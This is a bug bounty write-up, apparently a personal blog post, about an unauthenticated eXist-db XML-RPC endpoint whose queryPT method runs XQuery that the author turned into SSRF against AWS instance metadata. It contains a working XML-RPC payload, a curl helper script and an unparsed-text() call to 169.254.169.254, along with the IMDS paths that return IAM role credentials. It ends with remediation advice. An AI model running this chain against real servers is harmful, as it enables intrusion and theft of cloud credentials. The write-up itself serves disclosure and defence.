---
title: "eXist-db XML-RPC SSRF: When queryPT Met 169.254.169.254"
date: 2026-12-26 09:30:00 +0530
categories: [Bug Bounty]
tags: [SSRF, eXist-db, AWS, IMDS, XML-RPC, Bug Bounty]
description: "How an unauthenticated eXist-db XML-RPC endpoint let me run XQuery and reach AWS instance metadata, and why executeQuery gave me 24 and 25."
excerpt: "A quick writeup on how an open eXist-db XML-RPC endpoint turned a simple 1+1 query into SSRF against AWS IMDS."
image:
  path: /images/ssrf-cover.gif
---

> Before we start: the real host is swapped with example.com here, and anything sensitive in the screenshots is blacked out. Please don't ask for the target.
{: .prompt-warning }

# Intro

This was one of those findings where I thought I had something in the first five minutes, then spent way too long confused by a number, and then finally got the actual proof.

The target had an **eXist-db** instance sitting on the internet with `/exist/xmlrpc` exposed. I don't have much experience with eXist-db, so I mostly poked the XML-RPC methods, tried to understand what the server returned, and checked what an anonymous user could actually do.

Turns out, a lot.

The instance was running **eXist-db 6.2.0** on **Windows Server 2022**. I pulled those from XQuery itself later:

```text
util:system-property('os.name')   -> Windows Server 2022
system:get-exist-home()           -> D:\eXist-db
system:get-version()              -> 6.2.0
```

That should already give you an idea of where this is going.

# The 24 / 25 confusion

My first tries used the `executeQuery` XML-RPC method. I sent a small XQuery test and the server returned `200 OK` with a tiny body. Something like:

```text
24
25
```

The ID went up by one every time I sent a new request. For a second I thought that was my evaluated result or some internal counter I could use. Nope.

`executeQuery` doesn't return the evaluated output. It returns a **query handle** (an ID for the submitted query), and you need to call the `retrieve` method with that handle to get the actual result. So all I had at that point was "the server accepts a query". Zero impact proven.

Lesson learned the hard way: check what the method is actually supposed to return before writing anything down.

# queryPT is the method that gives you output

After going through the eXist-db XML-RPC methods again, I switched to **`queryPT`**. This one takes the XQuery source Base64-encoded in the first param, plus an empty struct as the second param, and returns the evaluated result directly.

The payload I used:

```xml
<?xml version="1.0"?>
<methodCall>
  <methodName>queryPT</methodName>
  <params>
    <param><value><base64>MSsx</base64></value></param>
    <param><value><struct></struct></value></param>
  </params>
</methodCall>
```

`MSsx` is just `1+1` in Base64. Send that to `/exist/xmlrpc` and the response has this in the XML-RPC struct:

```xml
<name>type</name><value>xs:integer</value>
<name>value</name><value>2</value>
```

![Burp Repeater showing unauthenticated queryPT request and response with sensitive parts blacked out](/images/ssrf-querypt-burp.jpg)

*The real Burp request. Host, base64 payload and the response values are blacked out here.*

Still no cookies, still no auth header. Now it was confirmed that `queryPT` executes XQuery as the guest user and gives the output back.

# From 1+1 to 169.254.169.254

Now the obvious question: can the XQuery reach things the server can reach?

`unparsed-text()` fetches a URL and returns the body as a string. If it's enabled in the query context, that means the eXist-db process itself makes the HTTP request.

I didn't want to mess with anything sensitive first, so I tested it against the AWS metadata endpoint with a harmless path:

```bash
TARGET="http://example.com:8080"

q() {
  b64=$(printf '%s' "$1" | base64 -w0)
  curl -s -H 'Content-Type: text/xml' \
    --data "<?xml version=\"1.0\"?><methodCall><methodName>queryPT</methodName><params><param><value><base64>${b64}</base64></value></param><param><value><struct></struct></value></param></params></methodCall>" \
    "${TARGET}/exist/xmlrpc"
}

q "unparsed-text('http://169.254.169.254/latest/meta-data/hostname')"
```

The `value` in the response came back as the instance hostname (`ip-10-137-***`). That was the SSRF proof. Quick chain for anyone who likes diagrams:

```text
attacker -> POST /exist/xmlrpc (queryPT, no auth)
         -> eXist-db runs XQuery as guest
         -> unparsed-text('http://169.254.169.254/...')
         -> EC2 IMDSv1 responds (no token needed)
         -> metadata comes back in the XML-RPC response
```

# What metadata came back

IMDSv1 was enabled, so no session token was required. Just calling the paths directly through `unparsed-text()` returned:

- `/latest/meta-data/` -> the usual directory listing (`ami-id`, `hostname`, `iam/`, `identity-credentials/`, `instance-id`, etc.)
- `/latest/meta-data/hostname` -> `ip-10-137-***`
- `/latest/meta-data/instance-id` -> `i-04d0...`
- `/latest/meta-data/placement/availability-zone` -> `us-east-1a`
- `/latest/meta-data/local-ipv4` -> `10.137.***.***`
- `/latest/meta-data/instance-type` -> `m5.xlarge`
- `/latest/meta-data/ami-id` -> `ami-0163...`
- `/latest/meta-data/iam/info` -> account ID, instance profile ARN and profile ID
- `/latest/meta-data/iam/security-credentials/` -> the attached IAM role name

And yes, before someone asks: the role had an instance profile attached, and `/latest/meta-data/iam/security-credentials/<role>` returned the temporary credentials JSON. I'm not putting any of that here. The screenshot below is the Burp Repeater tab where I pulled it, with the request body and the entire response blacked out.

![Burp Repeater credentials tab with the response fully blacked out](/images/ssrf-creds-burp.jpg)

*The creds tab. Everything that mattered is redacted, which is the only version of this screenshot that should be public.*

I didn't use the credentials for anything else. Once you can read instance metadata and the attached role's credentials, the report is already as strong as it gets. Touching more infrastructure after that is just unnecessary risk.

# Why it matters

Three small things lined up badly:

1. `/exist/xmlrpc` was reachable from the internet and `queryPT` worked without authentication.
2. Guest XQuery could call `unparsed-text()` with arbitrary URLs, including link-local addresses.
3. The EC2 instance used IMDSv1 (no token requirement) and had an IAM role attached.

Any one of those being fixed kills the chain. Together, an anonymous user on the internet can read the instance metadata, the AWS account ID, the role identity, and the role's temporary credentials.

# How to fix it

If you're running eXist-db in front of the internet:

- Require authentication on `/exist/xmlrpc` and don't let anonymous users call `queryPT` or `executeQuery`.
- Check what query functions guest users can access. `unparsed-text()` is not something you want randoms calling.
- Enforce **IMDSv2** (`HttpTokens=required`) on EC2, and set the metadata hop limit to `1` if you don't need containers.
- Block outbound access to `169.254.169.254` from the app server if it doesn't need metadata.
- Keep the instance profile permissions as small as possible anyway.

# Final thoughts

The part that took the longest wasn't finding the endpoint or getting SSRF. It was understanding that `executeQuery` returns handles and not results. I feel like a lot of people would look at `24` and `25` and either assume it's nothing or assume it's some hidden output. Reading the method documentation properly solved it.

Also, test with `1+1` and `hostname` first. You don't need to dump keys to prove SSRF, and if the keys happen to be reachable too, that's the point where you stop and report it.

Target stays private. Thanks for reading.
